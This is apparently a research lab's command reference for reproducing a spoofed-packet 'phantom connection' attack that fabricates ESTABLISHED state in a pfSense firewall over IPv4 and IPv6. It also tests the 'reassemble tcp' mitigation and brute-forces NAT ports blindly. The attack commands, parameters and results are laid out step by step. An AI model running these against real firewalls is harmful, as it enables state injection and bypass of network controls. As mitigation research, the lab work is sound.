# Phantom Lab — Setup & Verification Commands

Status: **IPv4 attack confirmed working** (ESTABLISHED:ESTABLISHED at TTL=3, TIME_WAIT:TIME_WAIT at TTL=64). **IPv6 attack confirmed working** (same pattern, HLIM=3 vs HLIM=64). Full topology/background/research write-up lives in `Claude.md` — this file is the command reference for rebuilding node state after a restart and for re-running the experiments.

---
![pfsense-lab-topology](images/pfsense-lab-topology.jpg)
## Addressing plan

### IPv4

| Segment | Subnet | Addresses |
|---|---|---|
| ClientLAN (LAN side) | `192.168.10.0/24` | Client `.10`, AttackerA `.20`, RouterA `.1` |
| RouterA ↔ pfSense LAN link | `192.168.20.0/30` | RouterA `.1`, pfSense LAN `.2` |
| pfSense WAN ↔ RouterB link | `10.0.1.0/30` | pfSense WAN `.1`, RouterB `.2` |
| ServerLAN (WAN side) | `10.0.2.0/24` | RouterB `.1`, Server `.10`, AttackerB `.20` |

### IPv6

| Segment | Prefix | Addresses |
|---|---|---|
| ClientLAN (LAN side) | `fd00:10::/64` | Client `::10`, AttackerA `::20`, RouterA `::1` |
| RouterA ↔ pfSense LAN link | `fd00:20::/64` | RouterA `::1`, pfSense LAN `::2` |
| pfSense WAN ↔ RouterB link | `fd01:1::/64` | pfSense WAN `::1`, RouterB `::2` |
| ServerLAN (WAN side) | `fd01:2::/64` | RouterB `::1`, Server `::10`, AttackerB `::20` |

**Note:** point-to-point links use `/64` for both protocols (not `/30`/`/127`) on the IPv6 side specifically — a `/127` was tried first but `::1`/`::2` straddle a subnet boundary under `/127` math (valid pairs are `::0`/`::1`, `::2`/`::3`, not `::1`/`::2`), which caused `RTNETLINK answers: No route to host` when adding the RouterA route. `/64` sidesteps this.

**Reminder:** `lab-toolbox` nodes lose all IP/route config on every container restart (no persistent network config daemon) — all of the `ip addr`/`ip route` commands below need to be re-run after any Stop (not Suspend) of a node.

---

## IPv4 experiment

### Node configuration

```bash
# Client (SwitchA segment, with AttackerA and RouterA)
ip addr add 192.168.10.10/24 dev eth0
ip route add default via 192.168.10.1

# AttackerA (SwitchA segment, alongside Client)
ip addr add 192.168.10.20/24 dev eth0
ip route add default via 192.168.10.1

# RouterA (ClientLAN-facing + pfSense-LAN-facing — confirm which physical
# interface is which for your actual GNS3 wiring before assuming eth0/eth1)
ip addr add 192.168.10.1/24 dev eth0    # ClientLAN side
ip addr add 192.168.20.1/30 dev eth1    # link to pfSense LAN
sysctl -w net.ipv4.ip_forward=1
ip route add 10.0.2.0/24 via 192.168.20.2   # ServerLAN via pfSense LAN

# RouterB (pfSense-WAN-facing + ServerLAN-facing — confirm wiring, same caveat)
ip addr add 10.0.1.2/30 dev eth0        # link to pfSense WAN
ip addr add 10.0.2.1/24 dev eth1        # ServerLAN side
sysctl -w net.ipv4.ip_forward=1
ip route add 192.168.10.0/24 via 10.0.1.1   # ClientLAN via pfSense WAN

# Server (SwitchB segment, with AttackerB and RouterB)
ip addr add 10.0.2.10/24 dev eth0
ip route add default via 10.0.2.1

# AttackerB (SwitchB segment, alongside Server)
ip addr add 10.0.2.20/24 dev eth0
ip route add default via 10.0.2.1
```

### pfSense configuration

```
Interfaces:
  LAN eth1: 192.168.20.2/30
  WAN eth0: 10.0.1.1/30
```

```bash
# Static routes (shell — kernel-level, does NOT survive reboot;
# use System > Routing > Gateways + Static Routes in the GUI for persistence)
route add -net 192.168.10.0/24 192.168.20.1   # to ClientLAN via RouterA
route add -net 10.0.2.0/24 10.0.1.2           # to ServerLAN via RouterB
```

**Firewall rule fix (hit during build):** default LAN "allow" rule's source alias (`LAN net`) only matches pfSense's own directly-connected `192.168.20.0/30`, not the routed `192.168.10.0/24` ClientLAN one hop out via RouterA. Fix: set the rule's **Source** to `any` (simplest for a closed lab).

**Outbound NAT:** set to **disabled** mode (not the Automatic default) so source IPs aren't rewritten — would break the spoofing premise otherwise. Confirmed via `pfctl -s nat` showing no active `nat on ...` line.

### Verification

```bash
# On each Docker node after configuring:
ip a
ip r
cat /proc/sys/net/ipv4/ip_forward   # confirm forwarding is on (RouterA/RouterB only). Should say 1

# On pfSense:
netstat -rn       # Show routes
pfctl -s nat      # confirm no active NAT translation
pfctl -s state    # watch state table during tests
pfctl -st         # state timeouts settings (-s timeouts)
pfctl -F state    # Flush state table

# Watch for blocked traffic while testing:
tail -f /var/log/filter.log

# Real end-to-end connectivity test (do this BEFORE the spoofing test):
# Server:
nc -l 4444
# Client:
nc 10.0.2.10 4444
# → confirm pfctl -s state shows both-direction ESTABLISHED with real IPs
```

### Attack commands

```bash
# AttackerA — spoof Client's SYN
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 --sport 51000 --dport 4444 --ttl 3 --flags S --seq 1000

# AttackerB — spoof Server's SYN-ACK
python3 spoof_syn.py --src 10.0.2.10 --dst 192.168.10.10 --sport 4444 --dport 51000 --ttl 3 --flags SA --seq 2000 --ack 1001

# AttackerA — spoof the closing ACK
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 --sport 51000 --dport 4444 --ttl 3 --flags A --seq 1001 --ack 2001
```

Expect `pfctl -s state`: `SYN_SENT:CLOSED` → `ESTABLISHED:SYN_SENT` → `ESTABLISHED:ESTABLISHED`.

### Negative control

Before running: put a real listener on Server (`nc -l 4444`) so the real Server's genuine reply to the now-reaching spoofed SYN is a real SYN-ACK, not a confounding closed-port RST.

Same 3 commands, `--ttl 64` instead of `--ttl 3`. Expect `pfctl -s state`: `TIME_WAIT:TIME_WAIT` almost immediately (real Client gets an unsolicited SYN-ACK it never requested and fires a real RST).

---

## IPv6 experiment

### Node configuration

```bash
# Client
ip -6 addr add fd00:10::10/64 dev eth0
ip -6 route add default via fd00:10::1

# AttackerA
ip -6 addr add fd00:10::20/64 dev eth0
ip -6 route add default via fd00:10::1

# RouterA (confirm actual eth-to-link mapping before assuming — see IPv4 note above)
ip -6 addr add fd00:10::1/64 dev eth0
ip -6 addr add fd00:20::1/64 dev eth1
sysctl -w net.ipv6.conf.all.forwarding=1
ip -6 route add fd01:2::/64 via fd00:20::2   # ServerLAN via pfSense LAN

# RouterB — eth0 is the pfSense-facing interface on this build (confirmed by
# physical wiring check), eth1 is ServerLAN-facing
ip -6 addr add fd01:1::2/64 dev eth0   # link to pfSense WAN
ip -6 addr add fd01:2::1/64 dev eth1   # ServerLAN
sysctl -w net.ipv6.conf.all.forwarding=1
ip -6 route add fd00:10::/64 via fd01:1::1   # ClientLAN via pfSense WAN

# Server
ip -6 addr add fd01:2::10/64 dev eth0
ip -6 route add default via fd01:2::1

# AttackerB
ip -6 addr add fd01:2::20/64 dev eth0
ip -6 route add default via fd01:2::1
```

### pfSense configuration

```
Interfaces:
  LAN: Static IPv6, fd00:20::2/64
  WAN: Static IPv6, fd01:1::1/64
```

```bash
# Static routes (shell — same non-persistence caveat as IPv4)
route add -inet6 fd00:10::/64 fd00:20::1   # to ClientLAN via RouterA
route add -inet6 fd01:2::/64 fd01:1::2     # to ServerLAN via RouterB
```

**Firewall rule fix (same class of bug as IPv4, plus one more wrinkle):** the LAN allow rule was still **IPv4-only** in its Address Family setting — pfSense's auto-generated default rule doesn't cover IPv6 at all until changed. Fixed by setting the rule's Address Family to **IPv4+IPv6** (or adding a parallel IPv6 rule) with Source `any`, same routed-subnet reasoning as the IPv4 fix.

**NAT:** no NAT66/NPt configured — confirm `pfctl -s nat` shows nothing IPv6-related, same spirit as the IPv4 NAT check.

### Editing `config.xml` directly (used for the firewall-rule fix above)

```bash
xmllint --noout /cf/conf/config.xml   # validate syntax before reloading
cp /cf/conf/config.xml /cf/conf/config.xml.bak   # backup first
# edit with vi, save
rm /tmp/config.cache   # REQUIRED — filter_configure() reads the stale cache
                       # otherwise, even after editing config.xml on disk
/etc/rc.filter_configure
```

If a broader reload is ever needed (interface/routing changes, not just filter rules): `/etc/rc.reload_all` instead of `rc.filter_configure` — reparses everything, not just the packet filter.

### Verification

```bash
# On each Docker node:
ip -6 addr show
ip -6 route show
ip -6 route get fd01:2::10   # confirm actual route resolution for a specific target
ip -6 neigh show             # confirm NDP resolved (REACHABLE/STALE, not FAILED)

# On pfSense:
netstat -rn -f inet6
route -6 get fd00:10::10
route -6 get fd01:2::10
pfctl -s rules | grep -i inet6   # confirm the IPv6 firewall rule actually loaded
pfctl -s state

# Watch for blocked traffic while testing:
tail -f /var/log/filter.log

# Real end-to-end connectivity test (before the spoofing test):
# Server:
nc -6 -l 4444
# Client:
nc -6 fd01:2::10 4444
# → confirm pfctl -s state shows both-direction ESTABLISHED with real v6 addrs
```

(`nc` flag syntax varies by build — `netcat-openbsd` uses `-6 -l 4444`; traditional/GNU netcat may need `-6 -l -p 4444`; `ncat` uses the same `-6 -l 4444` form. Check `nc -h` on the actual container if a variant errors.)

### Attack commands

```bash
# AttackerA — spoof Client's SYN
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags S --seq 1000

# AttackerB — spoof Server's SYN-ACK
python3 spoof_syn.py --v6 --src fd01:2::10 --dst fd00:10::10 \
    --sport 4444 --dport 51000 --hlim 3 --flags SA --seq 2000 --ack 1001

# AttackerA — spoof the closing ACK
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags A --seq 1001 --ack 2001
```

Confirmed: `pfctl -s state` shows the phantom connection reach `ESTABLISHED:ESTABLISHED`.

### Negative control

Same listener note as IPv4 — have `nc -6 -l 4444` running on Server first, so the real Server's reply to the now-reaching spoofed SYN is a genuine SYN-ACK rather than a confounding closed-port RST.

Same 3 commands, `--hlim 64` instead of `--hlim 3`.

Confirmed: `pfctl -s state` shows `TIME_WAIT:TIME_WAIT` (real Client gets an unsolicited SYN-ACK and fires a real RST), in contrast to the clean `ESTABLISHED:ESTABLISHED` path at HLIM=3.

---

## Testing `scrub reassemble tcp` mitigation — IPv6

**Status: tested, confirmed working as a per-flow TTL/HLIM floor, confirmed NOT
sufficient to stop the state-fabrication attack.**

### Why this needs a manual edit, not a GUI toggle

pfSense's web GUI only exposes a global "Disable Firewall Scrub" checkbox
(System > Advanced > Firewall & NAT). Left unchecked (the default), pfSense
auto-generates `scrub on $LAN/$WAN inet6 all fragment reassemble` for every
interface — confirmed against a real pfSense-generated ruleset in Netgate's own
bug tracker (redmine.pfsense.org #12872). **`fragment reassemble` and
`reassemble tcp` are different scrub options** — the GUI only ever emits the
former. `reassemble tcp` (the stateful TCP normalizer that enforces a TTL/HLIM
floor per state) has no GUI exposure in any pfSense version checked and has to
be hand-added to the compiled ruleset.

### Enabling it

```bash
# On pfSense console (option 8, Shell) or SSH:

# 1. See the current auto-generated scrub lines (macros $LAN/$WAN are left
#    unexpanded in this file — pfctl resolves them at load time)
pfctl -sr | grep -i scrub

# 2. Back up the currently-loaded compiled ruleset
cp /tmp/rules.debug /tmp/rules.debug.bak

# 3. Edit /tmp/rules.debug directly (vi) — append " reassemble tcp" to the end
#    of the $LAN and $WAN inet6 lines, e.g.:
#      scrub on $LAN inet6 all     fragment reassemble reassemble tcp
#    ("fragment reassemble"/"reassemble tcp" are independent scrub-opt clauses;
#    order and spacing don't matter beyond both being present on the line)

# 4. Load the modified ruleset directly (bypasses config.xml/filter_configure —
#    kernel-level only, same non-persistence as the route-add workaround used
#    elsewhere in this doc; doesn't survive rc.filter_configure or reboot,
#    which is fine for a verification run)
pfctl -f /tmp/rules.debug

# 5. Confirm it took
pfctl -sr | grep -i scrub
# -> expect "... inet6 all fragment reassemble reassemble tcp" on both LAN and WAN
```

### Known confound, ruled out

FreeBSD pf has a long-standing bug (FreeBSD PR 172648) where `reassemble tcp` can
corrupt the IPv6 TCP checksum on SYN-ACK packets when TCP timestamps (RFC 1323)
are in use — IPv4 unaffected. Re-ran the plain IPv6 `nc -6` connectivity test
(no attackers) after enabling the rule: **passed, ordinary IPv6 TCP unaffected**
in this build. Confound ruled out before trusting the results below.

### Test 1 — HLIM=3 alone (baseline: does a flow with no prior floor still die?)

```bash
# Server:
nc -6 -l 4444

# Client (real address, single packet, no prior packet on this flow):
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags S --seq 1000
```

**Result: Server never receives it.** No packet appears in a `tcpdump -i eth0 -n
host fd00:10::10` capture on Server. Confirms the floor is self-seeded per flow —
with nothing established yet, HLIM=3 dies at RouterB exactly as it does without
the scrub rule active.

### Test 2 — HLIM=4 then HLIM=3 on the same flow (does an established floor rescue a later low-HLIM packet?)

Suppress Client's own kernel from auto-RSTing the real SYN-ACK it's about to
receive (it was never Client's own socket that sent the raw SYN, so the kernel
would otherwise tear the state down immediately):

```bash
# On Client, before sending anything:
nft add table inet filter
nft add chain inet filter input { type filter hook input priority 0 \; }
nft add rule inet filter input tcp dport 51000 counter drop
```

```bash
# Server — listener + capture:
nc -6 -l 4444 &
tcpdump -i eth0 -n host fd00:10::10

# Client — packet 1: HLIM=4, genuinely reaches Server, establishes a floor
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 4 --flags S --seq 1000

# Client — packet 2: SAME src port (same flow/state), HLIM=3 — on its own
# (per Test 1) this dies at RouterB
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags S --seq 1000
```

**Result: both packets reach Server.**

```
listening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes
02:08:04.667761 IP6 fd00:10::10.51000 > fd01:2::10.4444: Flags [S], seq 1000, win 8192, length 0
02:08:04.667786 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
02:08:05.729531 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
02:08:07.777576 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
02:08:11.524641 IP6 fd00:10::10.51000 > fd01:2::10.4444: Flags [S], seq 1000, win 8192, length 0
02:08:11.524657 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
02:08:15.586407 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
02:08:23.777411 IP6 fd01:2::10.4444 > fd00:10::10.51000: Flags [S.], seq 2259631232, ack 1001, win 64800, options [mss 1440], length 0
```

Line 5 (`02:08:11`) is a genuine second SYN from Client — not a Server-side
retransmit artifact (those are lines 3/4/7/8, source Server, on a doubling
backoff: ~1.06s/2.05s/4.06s/8.19s). Server's near-instant (16µs) reply to it,
reusing the same ISN (`2259631232`), is the standard kernel behavior for a
duplicate SYN arriving on an already-half-open connection — i.e. Server treated
packet 2 as belonging to the same pending connection as packet 1, meaning packet
2 reached it. Cleanup after: `pkill nc` on Server, `nft delete table inet
filter` on Client.

**Conclusion from Tests 1+2:** the TTL/HLIM floor enforcement in `reassemble tcp`
is real and does engage — but only within a flow that already has an established
floor from an earlier, higher-value packet. A flow that starts low from its very
first packet has no floor to compare against and is unaffected.

### Test 3 — full attack re-run with `reassemble tcp` active

Exactly the original 3-command IPv6 attack sequence (uniform HLIM=3 throughout,
no prior higher-HLIM packet on this flow):

```bash
nc -6 -l 4444   # Server, real listener first

python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags S --seq 1000
python3 spoof_syn.py --v6 --src fd01:2::10 --dst fd00:10::10 \
    --sport 4444 --dport 51000 --hlim 3 --flags SA --seq 2000 --ack 1001
python3 spoof_syn.py --v6 --src fd00:10::10 --dst fd01:2::10 \
    --sport 51000 --dport 4444 --hlim 3 --flags A --seq 1001 --ack 2001
```

**Result: attack still succeeds.** `pfctl -s state` progresses `SYN_SENT:CLOSED`
→ `ESTABLISHED:SYN_SENT` → `ESTABLISHED:ESTABLISHED`, identical to the
unmitigated run — `reassemble tcp` does not stop it.

### Finding

`reassemble tcp`'s TTL/HLIM floor enforcement is real and measurable (Test 2),
but only applies within an already-established flow — it provides no protection
against a flow that is uniformly low-TTL from its first packet (Test 1), which is
precisely the structure of the state-fabrication attack under study (Test 3).
The documented mitigation is mechanistically the wrong defense for this attack
class: it catches mid-flow TTL evasion (an attacker's low-TTL packet inserted
into an already-legitimate, higher-TTL flow), not single-shot state fabrication
where the entire forged flow is internally consistent from the first packet
onward. Its also per connection so same source but different destination does not share the same ttl floor.

## NAT experiment — IPv4 — COMPLETED, attack succeeds via brute force

### Why Manual mode instead of Automatic
Routes to ClientLAN/ServerLAN were only ever added at the kernel level via
`route add` in the pfSense shell, never saved into pfSense's own config
(System > Routing > Static Routes). Automatic outbound NAT only covers
subnets pfSense's config itself knows about (directly-connected interfaces
plus *configured* static routes), so it would not have covered
`192.168.10.0/24`. Used Manual (`advanced`) mode instead with one explicit
rule, which doesn't depend on that auto-detection at all.

### Finding the correct `mode` value for this build
No GUI access (console-only). Confirmed the literal config value for "Manual
Outbound NAT rule generation" by reading pfSense's own source on the box
rather than guessing from external docs (the internal string has varied
across versions/docs):
```bash
grep -n "automatic\|hybrid\|advanced\|disabled" /usr/local/www/firewall_nat_out.php
```
-> confirmed `advanced` is the value this build (2.7.2) uses for Manual mode.

### config.xml edit
Same procedure as the earlier NAT-disable and IPv6-rule-fix edits (validate
-> backup -> edit -> clear cache -> reload):
```bash
cp /cf/conf/config.xml /cf/conf/config.xml.bak
# edit /cf/conf/config.xml (vi, or nano - this image didn't have vi)
xmllint --noout /cf/conf/config.xml
rm /tmp/config.cache
/etc/rc.filter_configure
```
Rule added inside `<nat><outbound>`:
```xml
<nat>
    <outbound>
        <mode>advanced</mode>
        <rule>
            <interface>wan</interface>
            <source>
                <network>192.168.10.0/24</network>
            </source>
            <sourceport></sourceport>
            <destination>
                <any/>
            </destination>
            <target></target>
            <targetip></targetip>
            <targetip_subnet>0</targetip_subnet>
            <natport></natport>
            <dstport></dstport>
            <descr><![CDATA[ClientLAN - NAT brute-force experiment]]></descr>
        </rule>
    </outbound>
</nat>
```
`<target>`/`<targetip>`/`<natport>` left empty = dynamic translation to the
WAN interface address with a randomized port (no Static Port flag) - needed
since a static-port rule would eliminate the thing being brute-forced.

### Verification
```bash
pfctl -s nat
# -> nat on em0 inet from 192.168.10.0/24 to any -> 10.0.1.1 port 1024:65535
```
Confirms: translation bound to `em0` (WAN - `em1` is LAN per the node
template settings, so `em0` is the correct egress interface for
ClientLAN->ServerLAN traffic), translating to the WAN address `10.0.1.1`,
port range the full default `1024:65535` (no static port, confirming random
port assignment across the whole range).

### Oracle-assisted proof of mechanism (sanity check only, not the real attack)
Read the NAT-assigned port directly from `pfctl -s state` after AttackerA's
spoofed SYN, then manually sent AttackerB's spoofed SYN-ACK with that known
port as `--dport` and `--dst` set to pfSense's WAN address (`10.0.1.1`)
instead of the real Client IP. Succeeded - state transitioned the same way
as the non-NAT attack. Confirms NAT doesn't break the underlying mechanism,
only adds the port as an unknown that has to be supplied correctly. (This
step used privileged access to the firewall's own state table that a real
attacker would not have - it validates the mechanism only, not blind
feasibility.)

### Feasibility check before building the brute-force
```bash
pfctl -st
# -> tcp.first (SYN_SENT) timeout = 120s
```
Full port range to search: `1024-65535` = 64,511 values. Measured actual
send rate from AttackerB with `bench.py` (single long-lived process,
`verbose=0`, `inter=0` - per-process subprocess overhead rules out shelling
out per guess):
```
2000 packets in 1.42s -> 1411 pps
```
64,511 ports / 1,411 pps ~= 46s to sweep the entire range - comfortably
inside the 120s window, so a single full-range sweep per attempt is
sufficient (no need to repeatedly re-open the window with additional SYNs).

### Blind brute-force attack - SUCCEEDED
`sweep_nat_port.py` (in this folder) sprays spoofed SYN-ACKs across the full
port range from one long-lived process, with no read of `pfctl -s state`
beforehand:
```bash
# AttackerA - same SYN command as the original (non-NAT) attack, unchanged
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
    --sport 51000 --dport 4444 --ttl 3 --flags S --seq 1000

# AttackerB - blind sweep, no oracle
python3 sweep_nat_port.py --src 10.0.2.10 --dst 10.0.1.1 --sport 4444 --seq 2000 --ack 1001

# AttackerA - same closing ACK as the original attack, unchanged (reuses the
# already-established NAT binding for this flow automatically, no guess needed)
python3 spoof_syn.py --src 192.168.10.10 --dst 10.0.2.10 \
    --sport 51000 --dport 4444 --ttl 3 --flags A --seq 1001 --ack 2001
```
**Result:** `pfctl -s state` reached `ESTABLISHED:ESTABLISHED` - the phantom
connection succeeded with NAT enabled, port found entirely by brute force,
no privileged access to the firewall used.

### Key architectural note
With NAT on, AttackerB must target **pfSense's WAN address**, not the real
Client's IP - outbound NAT rewrites the source IP as well as the port, so
the real Client's address never appears on the WAN side at all once NAT is
enabled.

### Finding
NAT is not an effective mitigation against this attack in this
configuration: it does not prevent state fabrication, it only adds a
port-guessing step, and that step is brute-forceable well within pf's own
`SYN_SENT` timeout at the packet rate achievable from a single unprivileged
attacker node in this lab.

Files: `bench.py` (send-rate benchmark), `sweep_nat_port.py` (brute-force
driver) - both in this folder, transferred to AttackerB via `scp` to the
GNS3 VM then `docker cp` into the running container (no image rebuild
needed).

